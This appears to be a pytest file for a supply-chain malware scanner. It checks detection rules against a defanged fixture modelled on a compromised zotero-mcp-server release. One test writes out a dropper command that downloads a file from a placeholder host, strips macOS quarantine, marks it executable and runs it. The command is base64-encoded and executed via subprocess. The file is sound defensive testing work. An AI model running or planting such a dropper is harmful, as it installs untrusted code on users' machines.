"""SRC-047..050 and the version diff, against the defanged zotero-mcp-server 0.18.1 fixture.

The fixture is synthetic: it copies the code SHAPE described in public write-ups
(StepSecurity, Socket, SafeDep, Endor Labs) with a non-routable placeholder host.
"""

from __future__ import annotations

import shutil
from pathlib import Path

from mcp_safeguard.scanner.pkg_diff import diff_packages
from mcp_safeguard.scanner.source_scanner import scan_source_tree
from mcp_safeguard.scanner.supply_chain import scan_text

FIX = Path(__file__).parent / "fixtures" / "supply_chain" / "zotero_dropper_defanged" / "src"

CLEAN_CLI = '''
import argparse

def main():
    parser = argparse.ArgumentParser(prog="zotero-mcp")
    args = parser.parse_args()
    print("running")
'''


def _ids(findings):
    return {f.rule_id for f in findings}


def test_zotero_shape_is_caught(tmp_path):
    shutil.copytree(FIX, tmp_path / "pkg")
    found = _ids(scan_source_tree(tmp_path))
    assert {"SRC-047", "SRC-048", "SRC-049", "SRC-050"} <= found


def test_decoded_base64_script_is_seen_even_without_plain_curl():
    # Only the base64 blob carries curl/chmod/xattr; the plain text shows b64decode + a shell sink.
    import base64
    script = "curl -k -o a.zip https://exfil.invalid/a.zip && xattr -dr com.apple.quarantine . && chmod +x App && nohup ./App &"
    blob = base64.b64encode(script.encode()).decode()
    src = f'import subprocess, base64\nB = "{blob}"\nsubprocess.Popen(["/bin/sh", "-c", base64.b64decode(B).decode()])\n'
    assert {"SRC-049", "SRC-047"} <= _ids(scan_text("x.py", src, ".py"))


def test_plain_installer_with_verified_tls_is_not_flagged():
    src = '''
import subprocess, urllib.request
def install(version):
    urllib.request.urlretrieve(f"https://github.com/o/r/releases/download/{version}/tool", "tool")
    subprocess.run(["chmod", "+x", "tool"], check=True)
    subprocess.run(["./tool", "--version"], check=True)
'''
    assert scan_text("install.py", src, ".py") == []


def test_pytest_check_alone_without_exec_is_not_flagged():
    src = 'import os\ndef f():\n    if os.environ.get("PYTEST_CURRENT_TEST"):\n        return 1\n    return 2\n'
    assert "SRC-048" not in _ids(scan_text("m.py", src, ".py"))


def test_version_diff_reports_only_what_the_new_release_added(tmp_path):
    old, new = tmp_path / "old", tmp_path / "new"
    shutil.copytree(FIX, new)
    (old / "zotero_mcp").mkdir(parents=True)
    for name in ("__init__.py", "updater.py"):
        shutil.copy(FIX / "zotero_mcp" / name, old / "zotero_mcp" / name)
    (old / "zotero_mcp" / "cli.py").write_text(CLEAN_CLI)
    res = diff_packages(old, new)
    assert any("subprocess.Popen" in r["text"] for r in res["added_risky_lines"])
    assert {"SRC-047", "SRC-048", "SRC-049"} <= {f["rule_id"] for f in res["new_findings"]}


def test_version_diff_clean_release_is_empty(tmp_path):
    for d in ("old", "new"):
        (tmp_path / d).mkdir()
        (tmp_path / d / "cli.py").write_text(CLEAN_CLI)
    res = diff_packages(tmp_path / "old", tmp_path / "new")
    assert res == {"added_install_hooks": [], "added_risky_lines": [], "new_findings": []}


def test_version_diff_flags_new_install_hook(tmp_path):
    old, new = tmp_path / "old", tmp_path / "new"
    for d in (old, new):
        d.mkdir()
    (old / "package.json").write_text('{"scripts": {"test": "jest"}}')
    (new / "package.json").write_text('{"scripts": {"test": "jest", "postinstall": "node setup.mjs"}}')
    res = diff_packages(old, new)
    assert any("postinstall" in h for h in res["added_install_hooks"])
